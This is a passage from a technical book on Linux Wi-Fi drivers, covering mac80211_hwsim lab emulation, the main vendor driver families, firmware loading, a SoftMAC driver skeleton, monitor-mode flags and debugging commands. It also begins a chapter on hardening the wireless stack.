transmits, the module delivers the frame to every other hwsim radio tuned to the
same channel — an *ideal* medium with no loss and a fixed reported signal.

What is real in the lab: scanning, authentication and association, the WPA2 and
WPA3-SAE 4-way handshake, OWE, PMF/802.11w, hostapd as a full AP, monitor mode
and frame injection over the shared medium, and 802.11s mesh. What is synthetic:
there is no PHY, so bitrate/MCS, RSSI and most radiotap fields are emulated,
DFS/radar is simulated, and RF-only effects (interference, retries, hidden
nodes) do not occur. The lab's `wifi-env.sh` states this same honest boundary.

### 11.2.2 Parameters and creating radios

The module's parameters (from `modinfo`, verified against the 7.3 source):

| Parameter | Default | Meaning |
|---|---|---|
| `radios` | 2 | number of simulated radios created at load |
| `channels` | 1 | concurrent channels per radio (multi-channel) |
| `paged_rx` | false | use paged RX skbs instead of linear |
| `rctbl` | false | expose a rate-control table |
| `support_p2p_device` | false | add a P2P-Device interface type |
| `mlo` | false | advertise Multi-Link Operation (Wi-Fi 7) |
| `multi_radio` | false | multiple radios behind one `wiphy` |
| `regtest` | 0 | run a regulatory self-test scenario |

The simplest start is a count at load time:

```sh
modprobe mac80211_hwsim radios=4   # phy0..phy3, each with a wlanN netdev
```

Radios can also be created and destroyed at runtime over a **generic netlink**
family named `MAC80211_HWSIM`, using `HWSIM_CMD_NEW_RADIO` /
`HWSIM_CMD_DEL_RADIO` (the tool `hwsim` or any nl80211-style client). The same
family carries `HWSIM_CMD_FRAME` (the frame hand-off used by wmediumd),
`HWSIM_CMD_ADD_MAC_ADDR` for extra RX addresses, and
`HWSIM_CMD_START_PMSR`/`REPORT_PMSR` for simulated FTM peer measurement.

### 11.2.3 `wmediumd`: a realistic medium

Left alone, hwsim's medium is perfect, which is useless for studying loss,
roaming or rate control. **`wmediumd`** (a user-space daemon from the
mac80211_hwsim ecosystem) fixes that. It registers on the `MAC80211_HWSIM`
netlink family and asks the module to stop auto-delivering frames; instead every
`HWSIM_CMD_FRAME` is handed to `wmediumd`, which applies a path-loss or
SNR/per-link error model (from a small `libconfig` file of radio positions,
TX powers and a propagation model) and only then re-injects the frame — or drops
it. With it you get believable RSSI, distance-dependent rates and packet loss
between virtual nodes. `examples/drivers/wmediumd-demo.sh` shows a two-radio
log-distance setup; it is optional and prints a skip notice where `wmediumd` is
not installed.

### 11.2.4 In kernel selftests and in this book's lab

`mac80211_hwsim` is the backbone of upstream Wi-Fi testing: the kernel's own
tests under `tools/testing/selftests/` and `drivers/net/wireless/.../tests`, and
the external **hwsim** test suite (hostapd/wpa_supplicant's `tests/hwsim`), spin
up dozens of virtual radios to drive hostapd and wpa_supplicant through every
auth/key/roam path in CI — no radios harmed. The related `virt_wifi` driver (same
`virtual/` directory) is different: it wraps an existing Ethernet device to fake
a Wi-Fi netdev for container/VM plumbing, and does not simulate a medium.

In this book, the lab image `lab/wifi:7.3` boots Linux 7.3.8 under QEMU and
`lab/wifi-env.sh` loads `mac80211_hwsim` with three radios by default, wiring up
hostapd + wpa_supplicant/iwd exactly as two real devices would associate. Every
captured result in this chapter comes from that driver (§11.12).

## 11.3 The in-tree driver tree

Everything lives under `drivers/net/wireless/`, grouped by vendor. At 7.3:

```
drivers/net/wireless/
├── admtek/   atmel/   intersil/   zydas/        # historic / USB legacy
├── ath/      ar5523 ath5k ath6kl ath9k ath10k   # Atheros / Qualcomm
│             ath11k ath12k carl9170 wcn36xx wil6210
├── broadcom/ b43 b43legacy brcm80211(brcmsmac,brcmfmac)
├── intel/    ipw2x00 iwlegacy iwlwifi(dvm,mvm,mld)
├── marvell/  libertas mwifiex mwl8k
├── mediatek/ mt7601u  mt76(mt7601u,mt7915,mt7921,mt7925,mt7996,…)
├── microchip/ wilc1000
├── morsemicro/  (802.11ah / HaLow)
├── nxp/      nxpwifi            # the newer NXP FullMAC
├── purelifi/ plfxlc            # Li-Fi (light), uses mac80211
├── quantenna/ ralink(rt2x00)/  realtek(rtl818x,rtl8xxxu,rtlwifi,rtw88,rtw89)
├── rsi/  silabs/(wfx)  st/(cw1200)  ti/(wl1251,wlcore)
└── virtual/  mac80211_hwsim  virt_wifi
```

Each leaf is a kernel module (sometimes several — a core plus per-bus front
ends). `drivers/net/wireless/Kconfig` gates them; a stock distro kernel builds
almost all as modules and autoloads on device match.

## 11.4 The real driver families

These cannot run in the lab (no RF), so each is described from the 7.3 source and
labelled **not in the lab (needs <chip>)**. The consolidated map is §11.4.8.

### 11.4.1 Atheros / Qualcomm — the `ath` family

The best-documented corner of the subsystem, and the one that spans the whole
SoftMAC→FullMAC spectrum. *Not in the lab (needs an Atheros/QCA card).*

- **`ath5k`** — 802.11abg (AR5xxx), SoftMAC, **no firmware** at all; the MAC/PHY
  is register-level. A museum piece, still maintained.
- **`ath9k`** — 802.11n (AR92xx/AR93xx/AR95xx), PCIe and (as `ath9k_htc`) USB.
  SoftMAC, with an open HAL and **no firmware for PCIe** (the USB `htc` part
  loads a small `htc_*.fw`). The reference open driver and the gold standard for
  monitor mode and injection; much of the aircrack-ng era was built on it.
- **`ath10k`** — 802.11ac (QCA988x/QCA6174/QCA9377…). The pivot point: still a
  `mac80211` SoftMAC driver, but firmware-heavy, driven over a **WMI** firmware
  command interface, with PCIe, SDIO, USB and SNOC front ends and per-board data
  files. More of the MAC runs in firmware than on ath9k.
- **`ath11k`** — Wi-Fi 6 / 6E, 6 GHz (QCN9074, WCN685x, IPQ80xx). `mac80211`
  SoftMAC over WMI, PCIe and AHB/SoC. **Since Linux 5.6.**
- **`ath12k`** — Wi-Fi 7 / EHT / MLO (QCN92xx, WCN7850). WMI firmware, PCIe.
  **Since Linux 6.3.**
- **`ath6kl`** (SDIO/USB 802.11n FullMAC-style, embedded), **`ar5523`** (old
  USB), **`carl9170`** (USB 802.11n, the community rewrite of the AR9170 USB
  parts; SoftMAC, loads `carl9170-1.fw`), **`wcn36xx`** (on-SoC Qualcomm in
  phones), **`wil6210`** (60 GHz 802.11ad) round out the directory.

Shared `ath/regd.c` gives the family a common regulatory-hint path (§11.9).

### 11.4.2 Intel — `iwlwifi`

The driver in most laptops. *Not in the lab (needs an Intel card).* PCIe only,
SoftMAC, firmware-heavy, with a clean internal split: a **transport** layer
(`pcie/`), an **op-mode** that implements `ieee80211_ops`, and the firmware
image/TLV parsing under `fw/`. Three op-modes are registered (confirmed in
source): **`iwldvm`** (legacy 5000/6000-series), **`iwlmvm`** (the long-standing
op-mode for 7260 through AX2xx), and **`iwlmld`** (`mld/`, the newer multi-link
op-mode for Wi-Fi 7 BE200-class parts). A `mei/` component integrates with the
Intel CSME/ME on some platforms.

Firmware is versioned per device as `iwlwifi-<f>-<api>.ucode`; the driver probes
downward from the newest API it supports until a file is found, and Wi-Fi 6E/7
parts also need a signed platform NVM blob (`.pnvm`). Quirks: strict firmware/API
coupling (a kernel wants a matching `linux-firmware`), RF-kill and NVM handling,
and frequent "firmware crashed, dumping" events surfaced via devcoredump.

**iwd synergy:** `iwd` was written by Intel and speaks `nl80211` directly with a
very small footprint; it pairs naturally with `iwlwifi` (and works with any
SoftMAC driver). See §13 for `iwd` vs `wpa_supplicant`.

### 11.4.3 MediaTek — the `mt76` family

One shared `mt76` core library with per-chip modules; strong monitor/injection
and a favourite for OpenWrt APs. *Not in the lab (needs a MediaTek card).*
SoftMAC throughout.

- **`mt7601u`** — single-stream 802.11n USB, the classic cheap dongle.
- **`mt76x0`/`mt76x2`** — 802.11ac USB/PCIe.
- **`mt7615`/`mt7915`** — 802.11ac/ax (ax since mt7915), PCIe, AP-grade.
- **`mt7921`/`mt7922`** — Wi-Fi 6/6E, PCIe and USB, common in laptops.
  **mt7921 since Linux 5.12.**
- **`mt7925`** — Wi-Fi 7, PCIe/USB. **Since Linux 6.7.**
- **`mt7996`** — Wi-Fi 7 AP (EHT/MLO), PCIe. **Since Linux 6.2.**

### 11.4.4 Broadcom — `brcmfmac`, `brcmsmac`, `b43`

Broadcom is the canonical FullMAC vendor and the Wi-Fi in every Raspberry Pi.
*Not in the lab (needs a Broadcom card).*

- **`brcmfmac`** — **FullMAC** on `cfg80211`, the big one: SDIO, PCIe and USB
  front ends (`sdio.c`, `pcie.c`, `usb.c`, plus a `bca/` vendor variant). It
  loads a per-chip firmware `.bin`, a board-specific **NVRAM** `.txt`
  (calibration and board config — on the Pi it comes from the vendor), and a
  **CLM blob** of regulatory/channel data (`brcmf_c_process_clm_blob()`; a
  missing blob only limits channels). Monitor/injection are limited.
- **`brcmsmac`** — the older **SoftMAC** driver for BCM43xx 802.11n PCIe (from
  staging); firmware `brcm/bcm43xx*.fw`.
- **`b43`/`b43legacy`** — community `mac80211` SoftMAC for the classic BCM43xx;
  needs firmware extracted from the vendor driver with `b43-fwcutter`.

### 11.4.5 Realtek — `rtw88`/`rtw89`, `rtl8xxxu`, `rtlwifi`

Ubiquitous and cheap; historically the source of most "my USB Wi-Fi won't work"
pain. *Not in the lab (needs a Realtek card).* All SoftMAC.

- **`rtw89`** — Wi-Fi 6/6E (and 7 on newer parts), PCIe/USB (RTL8852/8922).
  **Since Linux 5.16.**
- **`rtw88`** — Wi-Fi 5 (RTL8822/8821/8723D), PCIe/USB/SDIO. **Since Linux 5.2.**
- **`rtl8xxxu`** — older Realtek USB (RTL8192CU/8188EU-class) as a lean
  `mac80211` driver. **Since Linux 4.3.**
- **`rtlwifi`** — the older PCIe/USB family (rtl8192ce/8188ee/8821ae…).
- The perennial trap: cards that only vendor out-of-tree trees cover — see
  §11.4.7.

### 11.4.6 Marvell / NXP and the embedded / IoT drivers

- **`mwifiex`** (Marvell, now NXP) — **FullMAC**, SDIO/PCIe/USB; firmware under
  `mrvl/`. Common on Chromebooks and the Pi-class SOMs. The newer **`nxpwifi`**
  continues the line for recent NXP parts.
- **`wilc1000`** (Microchip, SDIO/SPI 802.11n IoT) — moved out of staging into
  `microchip/` **in Linux 5.9**.
- **`wfx`** (Silicon Labs, SDIO/SPI 802.11n low-power) — a `mac80211` driver;
  mainlined out of staging into `silabs/` **in Linux 5.19**.
- **`rsi`** (Redpine/Silabs RS91xx, SDIO/USB, Wi-Fi+BT coex), **`cw1200`** (ST),
  **`wl1251`/`wlcore`** (TI), **`libertas`/`mwl8k`** (older Marvell),
  **`qtnfmac`** (Quantenna FullMAC), **`morsemicro`** (802.11ah / HaLow sub-GHz).
- **`plfxlc`** (pureLiFi) — not radio at all but optical Li-Fi over USB, riding
  `mac80211`. **Since Linux 5.19.** A reminder that "Wi-Fi driver" here means
  "registers with cfg80211/mac80211", not "uses 2.4/5/6 GHz".

### 11.4.7 USB oddities, staging, out-of-tree, and the historic drivers

- **USB, in-tree:** `zd1211rw` (ZyDAS, very old), `p54usb`/`p54pci` (Intersil/
  Prism, `p54`), `ar5523`, `mt7601u`, `rtl8xxxu`, `carl9170`, `ath9k_htc`.
- **Out-of-tree vendor trees — the perennial pain:** `rtl8188eu`, `rtl8821cu`,
  `rtl8812au`/`8814au`, `88x2bu` and friends. Common USB adapters (many
  "monitor-mode capable" dongles) ship chips whose only driver is a Realtek
  vendor DKMS tree, forked across dozens of GitHub repos, often lagging the
  current kernel API. Where an in-tree driver (`rtw88`/`rtl8xxxu`) covers the
  chip, prefer it; where it does not, a vendor DKMS module is the reality, with
  all the maintenance cost that implies. These are not in the mainline tree and
  not in the lab.
- **Historic / effectively dead:** `b43legacy`, `orinoco`/`hermes` (Agere/
  Prism-II PCMCIA — the 2000s), `atmel`, `admtek/adm8211`, `ipw2100`/`ipw2200`
  (`ipw2x00`), `iwlegacy` (3945/4965). Kept for old hardware; of historical
  interest for how WEXT-era drivers looked (§10.3).

### 11.4.8 The map

Driver → chips → bus → SoftMAC/FullMAC → firmware → since (kernel). "Since" is
the mainline release that first carried the driver at its current path; the
newer entries were verified by `git` tag against the 7.3 tree, the older ones are
from kernel history (see caveats). Firmware = package `linux-firmware` unless
noted.

| Driver | Chips / generation | Bus | MAC | Firmware | Since |
|---|---|---|---|---|---|
| `mac80211_hwsim` | virtual radios | — | SoftMAC | none | 2.6.26 |
| `ath5k` | AR5xxx 11abg | PCIe/PCMCIA | SoftMAC | none | 2.6.25 |
| `ath9k` | AR9xxx 11n | PCIe | SoftMAC | none (PCIe) | 2.6.27 |
| `ath9k_htc` | AR7010/AR9271 11n | USB | SoftMAC | `htc_*.fw` | 2.6.35 |
| `carl9170` | AR9170 11n | USB | SoftMAC | `carl9170-1.fw` | 2.6.37 |
| `ath10k` | QCA 11ac | PCIe/SDIO/USB | SoftMAC+WMI | `ath10k/` | 3.11 |
| `ath11k` | QCA Wi-Fi 6/6E | PCIe/AHB | SoftMAC+WMI | `ath11k/` | 5.6 |
| `ath12k` | QCA Wi-Fi 7 | PCIe | SoftMAC+WMI | `ath12k/` | 6.3 |
| `ath6kl` | AR600x 11n | SDIO/USB | FullMAC-ish | `ath6k/` | 3.2 |
| `wil6210` | 11ad 60 GHz | PCIe | FullMAC-ish | `wil6210/` | 3.9 |
| `iwlwifi` (dvm) | 5000/6000 11n | PCIe | SoftMAC | `iwlwifi-*.ucode` | 2.6.24 |
| `iwlwifi` (mvm) | 7260–AX2xx | PCIe | SoftMAC | `*.ucode`(+`.pnvm`) | 3.13 |
| `iwlwifi` (mld) | BE200 Wi-Fi 7 | PCIe | SoftMAC | `*.ucode`+`.pnvm` | 6.15 |
| `iwlegacy` | 3945/4965 | PCIe | SoftMAC | `iwlwifi-*.ucode` | 3.0 |
| `mt7601u` | MT7601 11n | USB | SoftMAC | `mediatek/` | 4.2 |
| `mt76x2`/`x0` | MT76x 11ac | PCIe/USB | SoftMAC | `mediatek/` | 4.16 |
| `mt7915` | MT7915 11ax | PCIe | SoftMAC | `mediatek/` | 5.8 |
| `mt7921`/`22` | Wi-Fi 6/6E | PCIe/USB | SoftMAC | `mediatek/` | 5.12 |
| `mt7925` | Wi-Fi 7 | PCIe/USB | SoftMAC | `mediatek/` | 6.7 |
| `mt7996` | Wi-Fi 7 AP | PCIe | SoftMAC | `mediatek/` | 6.2 |
| `brcmfmac` | BCM43xx FullMAC | SDIO/PCIe/USB | FullMAC | `brcm/`+NVRAM+CLM | 3.2 |
| `brcmsmac` | BCM43xx 11n | PCIe | SoftMAC | `brcm/bcm43xx*` | 3.2 |
| `b43`/`b43legacy` | BCM43xx | PCIe/SSB | SoftMAC | fwcutter-extracted | 2.6.24 |
| `rtw89` | RTL8852/8922 Wi-Fi6/7 | PCIe/USB | SoftMAC | `rtw89/` | 5.16 |
| `rtw88` | RTL882x Wi-Fi 5 | PCIe/USB/SDIO | SoftMAC | `rtw88/` | 5.2 |
| `rtl8xxxu` | RTL8192CU/8188EU | USB | SoftMAC | `rtlwifi/` (some) | 4.3 |
| `rtlwifi` | RTL8192/8821ae | PCIe/USB | SoftMAC | `rtlwifi/` | 2.6.38 |
| `mwifiex` | 88W8xxx | SDIO/PCIe/USB | FullMAC | `mrvl/` | 3.0 |
| `nxpwifi` | NXP IW6xx | SDIO/PCIe | FullMAC | `nxp/` | 7.3 |
| `wilc1000` | WILC1000/3000 | SDIO/SPI | SoftMAC | `mchp/`,`atmel/` | 5.9 |
| `wfx` | WF200 | SDIO/SPI | SoftMAC | `silabs/` | 5.19 |
| `rsi` | RS9113/9116 | SDIO/USB | FullMAC | `rsi/` | 3.15 |
| `plfxlc` | pureLiFi (light) | USB | SoftMAC | `plfxlc/` | 5.19 |
| `p54usb`/`p54pci` | Prism GT/Duette | USB/PCIe | SoftMAC | `isl*` | 2.6.19 |
| `zd1211rw` | ZD1211 11g | USB | SoftMAC | `zd1211/` | 2.6.18 |
| `orinoco`/`hermes` | Prism-II/Agere | PCMCIA/PCI | (pre-mac80211) | varies | historic |

### 11.4.9 Inheriting the originals

The original Chapter 11 condensed all of this into a single eight-row table and a
block of inspection commands. Both are preserved: the families table is expanded
into §11.4.8, and the inspection commands move to §11.9, where they are run for
real against a hwsim phy in §11.12.

## 11.5 Buses

The bus decides how firmware is pushed and how the chip is addressed; the same
chip family often appears on several.

- **PCIe** — the laptop/desktop path (`iwlwifi`, `ath1xk`, `mt7921`, `rtw89`,
  PCIe `brcmfmac`). High bandwidth; firmware loaded over the PCI memory window;
  device IDs in a `pci_device_id` table. MSI/MSI-X interrupts.
- **USB** — dongles and many embedded radios (`mt7601u`, `rtl8xxxu`,
  `ath9k_htc`, `carl9170`, `zd1211rw`, USB `brcmfmac`/`mwifiex`). Firmware
  downloaded over control/bulk endpoints; `usb_device_id` VID:PID table (§11.9).
  Limited by USB latency/bandwidth and prone to the out-of-tree problem of
  §11.4.7.
- **SDIO** — phones, tablets, SoMs, the Raspberry Pi (`brcmfmac`, `mwifiex`,
  `wilc1000`, `wfx`, `rsi`, `ath10k` SDIO). Low pin-count; the SDIO core enumerates
  the function and the driver matches on SDIO vendor/device IDs; firmware over
  CMD53 block transfers. Often paired with an SDIO Bluetooth function.
- **Platform / SoC** — Wi-Fi built into an SoC, probed from the device tree over
  AHB/SNOC rather than a discoverable bus (`ath11k` IPQ, `wcn36xx`, some TI
  `wlcore`). The driver binds by `compatible` string; regulatory and calibration
  come from firmware/NVRAM named in DT.

## 11.6 Firmware

Nearly every modern chip runs firmware loaded at probe. §10.4 gave the overview;
here is the mechanism and the per-vendor shape.

### 11.6.1 `/lib/firmware` and `request_firmware()`

A driver calls `request_firmware(&fw, "path/relative/to/lib/firmware", dev)` (or
the async `request_firmware_nowait()`); the kernel firmware loader finds the file
under `/lib/firmware/` (package **`linux-firmware`**), optionally honouring a
compressed `.xz`/`.zst` copy and the `firmware_class.path` override. Layout:

```
/lib/firmware/
├── iwlwifi-*.ucode        iwlwifi-cc-a0-*.ucode, *.pnvm      (Intel)
├── ath10k/ ath11k/ ath12k/  <chip>/<rev>/firmware-*.bin, board-2.bin
├── mediatek/mt7*           mt7921/ mt7925/ mt7996/ *.bin
├── rtw88/ rtw89/           rtw8852c_fw.bin ...
├── brcm/                   brcmfmac43455-sdio.bin + .clm_blob + .txt(NVRAM)
└── mrvl/  rsi/  silabs/  mchp/  ...
```

A driver may pull several files for one device — core firmware, an API/feature
blob, a board/calibration file and a regulatory blob — which is why a working
device still needs a *current* `linux-firmware`.

### 11.6.2 `iwlwifi` versions and the fw API

`iwlwifi` encodes a firmware **API number** in the filename
(`iwlwifi-<device>-<api>.ucode`) and probes from the highest API it supports
downward until a file exists; the loaded image is a TLV container parsed under
`fw/` (`fw/file.h`, `fw/img.c`, `fw/api/`) that advertises capabilities and
command versions back to the op-mode. Wi-Fi 6E/7 adds a separate signed platform
NVM (`.pnvm`) carrying 6 GHz power tables. The practical rule: match
`linux-firmware` to the kernel; an API mismatch means the device simply does not
come up, logged as "no suitable firmware found".

### 11.6.3 Broadcom NVRAM and the CLM blob

`brcmfmac` is the instructive case because it needs three files (§11.4.4): the
firmware `.bin`, an **NVRAM** `.txt` (board calibration/config — on the Pi the
vendor ships it; the driver can also read it from platform NVRAM), and a **CLM
blob** of channel/regulatory data processed by `brcmf_c_process_clm_blob()` — if
the blob is absent the driver warns and the device runs with limited channels
rather than failing. Getting the right NVRAM for a board is the usual Pi/SoM
bring-up hurdle.

### 11.6.4 Licensing

Wi-Fi firmware is **redistributable binary blobs**, not GPL source. `linux-
firmware` ships each vendor's files under that vendor's licence (free to
redistribute, not to modify); fully libre distributions omit them, which is why
some cards "work on Ubuntu but not on a libre kernel." This is also the security
argument of §12: firmware is a trust anchor and a frequent fix vehicle — keep it
current and, with kernel lockdown, prefer signed firmware where the platform
supports it.

## 11.7 Writing a SoftMAC driver: the skeleton

A minimal `mac80211` driver is mostly ceremony around the ops of §11.1.1. The
shape (`mac80211_hwsim_main.c` is the complete worked example — read it alongside
this):

```c
/* 1. allocate an ieee80211_hw with room for your private data */
hw = ieee80211_alloc_hw(sizeof(struct mydrv), &mydrv_ops);

/* 2. describe the radio */
SET_IEEE80211_DEV(hw, &pdev->dev);
SET_IEEE80211_PERM_ADDR(hw, mac_addr);
hw->wiphy->interface_modes =            /* what vifs you allow */
        BIT(NL80211_IFTYPE_STATION) | BIT(NL80211_IFTYPE_AP) |
        BIT(NL80211_IFTYPE_MONITOR);
hw->wiphy->bands[NL80211_BAND_2GHZ] = &mydrv_band_2ghz; /* chans, rates, HT */
ieee80211_hw_set(hw, SIGNAL_DBM);       /* capability flags (§11.8) */
wiphy_ext_feature_set(hw->wiphy, ...);  /* optional extended features */

/* 3. hand it to mac80211 */
ieee80211_register_hw(hw);
```

```c
/* 4. the ops: the mandatory core (plus whatever the chip offloads) */
static const struct ieee80211_ops mydrv_ops = {
    .tx               = mydrv_tx,          /* send one skb            */
    .start            = mydrv_start,       /* power up                */
    .stop             = mydrv_stop,        /* power down (suspend arg)*/
    .add_interface    = mydrv_add_if,      /* a vif appears           */
    .remove_interface = mydrv_remove_if,
    .config           = mydrv_config,      /* (hw, radio_idx, changed)*/
    .configure_filter = mydrv_filter,      /* RX filter / monitor     */
    /* optional: .set_key .conf_tx .sta_state .ampdu_action .hw_scan … */
};
```

`.tx` queues the frame to hardware and later calls
`ieee80211_tx_status()`; the RX path calls `ieee80211_rx()` with an
`ieee80211_rx_status`. A FullMAC skeleton instead does
`wiphy_new(&mydrv_cfg_ops, …)` / `wiphy_register()` and implements `.scan`,
`.connect`, `.start_ap`, etc. (§11.1.2). For the full build/test loop against
`mac80211_hwsim`, see §22.

## 11.8 Monitor and injection support — the flags

Whether a driver can do monitor mode and injection, and how faithfully, is
declared through capability flags; the stack and `iw`/radiotap read them (§17).

- **Interface modes:** a driver that supports monitoring sets
  `BIT(NL80211_IFTYPE_MONITOR)` in `wiphy->interface_modes` (and usually
  advertises valid interface *combinations* so a monitor vif can coexist with a
  managed one).
- **`IEEE80211_HW_*` flags** (`ieee80211_hw_set()`): `SIGNAL_DBM` (report RSSI in
  dBm), `WANT_MONITOR_VIF` (the driver wants to be told about monitor vifs),
  `SUPPORTS_TX_FRAG` (hardware fragmentation), `TX_AMSDU`, and many more; what a
  driver omits, `mac80211` either emulates or disables.
- **Radiotap TX flags** on an injected frame (`include/net/ieee80211_radiotap.h`)
  let user space control per-frame behaviour: `IEEE80211_RADIOTAP_F_TX_NOACK`
  (don't expect an ACK / don't retry), `F_TX_NOSEQNO` (use the frame's own
  sequence number), `F_TX_RTS`, `F_TX_CTS`. SoftMAC drivers (ath9k, mt76) honour
  these well; FullMAC drivers typically ignore injection entirely.

This is why §17's injection examples assume a SoftMAC card or `mac80211_hwsim` —
both carry the flags end to end.

## 11.9 Inspecting and debugging a driver

The inspection commands from the original chapter, now with the debug surface
around them. `examples/drivers/` runs these against a hwsim phy (§11.12).

```sh
lspci -k | grep -A3 -i network    # bound kernel driver (PCIe); or lsusb
readlink -f /sys/class/net/wlan0/device/driver   # which module is bound
ethtool -i wlan0                  # driver, version, firmware-version, bus
iw list                           # bands, channels, modes, HT/VHT/HE/EHT caps
iw phy phy0 info | grep -A20 'Supported interface modes'
```

- **sysfs** — `/sys/class/ieee80211/phyN/` carries the wiphy
  (`index`, `macaddress`, `name`, the `device` link back to the bus, child
  netdevs, rfkill state). `examples/drivers/sysfs-phy.sh` walks it.
- **debugfs** — `/sys/kernel/debug/ieee80211/phyN/` is the richest view:
  `hwflags` (the decoded `IEEE80211_HW_*` set of §11.8), `statistics/`, per-vendor
  trees (`iwlwifi/`, `ath1xk/`, `mt76/`) with firmware stats, FW dumps and
  register pokes. Mounted with `mount -t debugfs none /sys/kernel/debug`.
- **module parameters** — `modinfo -p <driver>` lists them; set at load
  (`modprobe iwlwifi power_save=0`) or via `/etc/modprobe.d/`. Many drivers take
  a `debug=` bitmask (`iwlwifi debug=0x...`, `ath1xk` likewise) that lifts
  dynamic-debug categories.
- **firmware debug** — a crashed firmware is dumped via **devcoredump**
  (`/sys/class/devcoredump/`); `iwlwifi` and `ath1xk` also expose
  trigger-based dumps under debugfs. `dmesg` carries the loaded firmware
  version and any "firmware not found/mismatch."
- **tracing** — `cfg80211`/`mac80211` and most drivers define tracepoints
  (`/sys/kernel/tracing/events/mac80211/`, `.../iwlwifi/` …); `iw event -f`
  is the user-space mirror of what the driver reports (§20).
- **regulatory hints** — a driver sets the regulatory context the core enforces:
  `wiphy->regulatory_flags`, a built-in `apply_custom_regulatory`, or a
  `REGULATORY_COUNTRY_IE`-driven hint; the shared `ath/regd.c` is the
  best-read example. See §12 for setting the domain and why it is a safety
  control, not a channel unlock.
- **adding a device ID** — for a USB chip, add the VID:PID to the driver's
  `usb_device_id` table and rebuild (quick test:
  `echo VVVV PPPP > /sys/bus/usb/drivers/<drv>/new_id`); for PCIe, extend the
  `pci_device_id` table, and often add a firmware/`cfg` entry so the right image
  and capabilities are selected.

### 11.9.1 Monitor-mode interfaces

Creating a monitor vif is the same `iw` dance regardless of driver (and works in
the lab on hwsim):

```sh
iw phy phy0 interface add mon0 type monitor   # dedicated monitor vif
ip link set mon0 up
# or flip an existing managed iface (needs it down first):
iw dev wlan0 set type monitor
```

Whether frames actually flow depends on the flags of §11.8. Full capture/
injection tooling is §17 and §19.

## 11.10 Submitting driver work upstream

The wireless subsystem uses the standard two-tree kernel flow (verified in
`MAINTAINERS`):

- **`wireless`** (`git://git.kernel.org/pub/scm/linux/kernel/git/wireless/
  wireless.git`) — fixes for the current release.
- **`wireless-next`** — features for the next merge window.
- **List:** `linux-wireless@vger.kernel.org`, archived on **lore.kernel.org/
  linux-wireless**. Patches go as plain-text email (`git send-email`), CC the
  driver's `MAINTAINERS` entry, pass `checkpatch.pl`, and are expected to build
  and, where possible, be exercised with `mac80211_hwsim`/hwsim selftests.
- The docs live at `wireless.docs.kernel.org` and in `Documentation/` /
  kernel-doc for `cfg80211`/`mac80211`.

No email addresses are reproduced here; use `scripts/get_maintainer.pl` on your
patch to find the current recipients.

## 11.11 A timeline of the driver subsystem

Milestones, from kernel history and (for the recent entries) `git` tags against
the 7.3 tree:

| When | Milestone |
|---|---|
| 2006 | `mac80211` (née d80211) and `cfg80211` merged; SoftMAC era begins (2.6.17–22) |
| 2007 | `nl80211` replaces Wireless Extensions as the config API (§10.3) |
| 2008 | `ath5k`, `ath9k`, `iwlwifi`, `b43`, `rt2x00` land — the open-driver wave |
| 2008 | `mac80211_hwsim` merged (2.6.26): the whole stack testable with no radio |
| 2011 | `brcmfmac`/`brcmsmac` leave staging — FullMAC Broadcom mainlined |
| 2013 | `ath10k` (3.11): 802.11ac, the SoftMAC-over-WMI firmware model |
| 2013 | `iwlwifi` `mvm` op-mode (3.13) — the modern Intel path |
| 2019 | `rtw88` (5.2): modern Realtek; firmware-offload SoftMAC |
| 2020 | `ath11k` (5.6): Wi-Fi 6 / 6E, 6 GHz; `wilc1000` out of staging (5.9) |
| 2021 | `rtw89` (5.16), `mt7921` (5.12): mainstream Wi-Fi 6/6E laptops |
| 2022 | `wfx`/`plfxlc` mainlined into `silabs/`/`purelifi/` (5.19) |
| 2023 | `ath12k` (6.3), `mt7996` (6.2): Wi-Fi 7 / EHT / MLO in tree |
| 2024 | `mt7925` (6.7): more Wi-Fi 7 silicon in tree |
| 2025 | `iwlwifi` `mld` op-mode (6.15): Intel's multi-link Wi-Fi 7 path |
| 2026 | `nxpwifi` (7.3): a new NXP FullMAC driver line |

The arc is steady: more of the MAC moving into firmware, FullMAC spreading on
SDIO/SoC, and each Wi-Fi generation (6 → 6E → 7, with MLO) arriving first in the
`ath`/`mt76`/`iwlwifi` SoftMAC drivers.

## 11.12 In the lab

Everything runnable here is `mac80211_hwsim` inside `lab/wifi:7.3` (Linux
7.3.8). The scripts under `examples/drivers/` and the driver run (`run.sh`)
produce `results/drivers-*.txt`:

- `drivers-modinfo.txt` — `modinfo mac80211_hwsim` and its parameters (§11.2.2).
- `drivers-iwlist.txt` — `iw phy info`: bands, modes, HT/VHT/HE/EHT caps.
- `drivers-ethtool.txt` — `ethtool -i` and the sysfs driver binding (§11.9).
- `drivers-sysfs.txt` — `/sys/class/ieee80211/phyN/` attributes.
- `drivers-multiradio.txt` — four radios created at once, phy→netdev→MAC.
- `drivers-debugfs.txt` — the phy's debugfs, including decoded `hwflags`.
- `drivers-wmediumd.txt` — the modelled medium, or an honest skip note.

<!-- include-code: bash ../examples/drivers/modinfo-hwsim.sh -->

<!-- include-code: bash ../examples/drivers/multi-radio.sh -->

The real-hardware families of §11.4 cannot be run here; they are described from
the 7.3 source and labelled "not in the lab."


# 12. Driver and Stack Hardening

The wireless stack has a large attack surface — it parses hostile frames
straight from the air — and powerful capabilities: monitor mode, frame
injection and soft-AP. Hardening it has two halves. First you have to know
*where* the kernel exposes the subsystem: the counters, object attributes and
tunables live across **procfs**, **sysfs** and **debugfs**, and a whole class of
knobs that used to be `/proc` files now live only behind **nl80211**. Second you
apply a configuration — sysctl, module, daemon and service — that is *optimal
and secure* for the role the host plays. This chapter is the reference for both:
an enumeration of every kernel-exposed Wi-Fi interface, then a hardened
configuration in four profiles with a checklist and an audit script.

Every path, value and counter below was dumped from a live lab kernel
(Linux 7.3.8 with `mac80211_hwsim`, one `hostapd` AP on `wlan0` and one
`wpa_supplicant` station on `wlan1`); the capture scripts are in
`examples/config/` and the raw output in `results/config-*.txt`. Values that a
software radio cannot produce honestly (real TX-power limits, device IRQs,
enforced regulatory domains) are marked *not reproducible on hwsim* rather than
invented. The stack mechanism itself is Chapter 10's subject, the crypto behind
`/proc/crypto` is Chapter 9's, daemon configuration detail is Chapter 13's, and
*using* debugfs and tracepoints to debug a live problem is Chapter 20's — this
chapter owns the **enumeration** of the entries and the **hardening** of them.

## 12.1 The kernel-exposed Wi-Fi interfaces: a map

![Figure 12.1: where each Wi-Fi knob and counter lives, and what moved to nl80211](diagrams/ch12-kernel-interfaces.svg)

A Wi-Fi device appears in the kernel as two objects: a **wiphy** (the radio, one
per physical PHY, named `phyN`) and one or more **netdevs** (the interfaces
